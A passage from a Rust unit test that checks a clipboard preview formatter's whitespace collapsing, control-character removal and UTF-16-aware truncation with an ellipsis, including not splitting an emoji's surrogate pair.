        assert_eq!(
            format_clipboard_preview("  first line\n\tsecond\x07  line  "),
            Some("first line second line".to_owned())
        );

        let exact_48 = "a".repeat(CLIPBOARD_PREVIEW_MAX_UTF16);
        assert_eq!(format_clipboard_preview(&exact_48), Some(exact_48));

        let over_48 = "a".repeat(CLIPBOARD_PREVIEW_MAX_UTF16 + 5);
        let truncated = format_clipboard_preview(&over_48).unwrap();
        assert_eq!(truncated, format!("{}…", "a".repeat(47)));
        assert_eq!(
            truncated.encode_utf16().count(),
            CLIPBOARD_PREVIEW_MAX_UTF16
        );

        // 第 47、48 个 UTF-16 单元是一个 4 字节 emoji（2 个 UTF-16 单元）：
        // 放不进「正文 + 1 单元的 `…`」上限时应整颗退掉，不在半个代理对处截断。
        let with_emoji = format!("{}😀tail", "a".repeat(46));
        let emoji_truncated = format_clipboard_preview(&with_emoji).unwrap();
        assert_eq!(emoji_truncated, format!("{}…", "a".repeat(46)));
        assert_eq!(emoji_truncated.encode_utf16().count(), 47);
    }
}
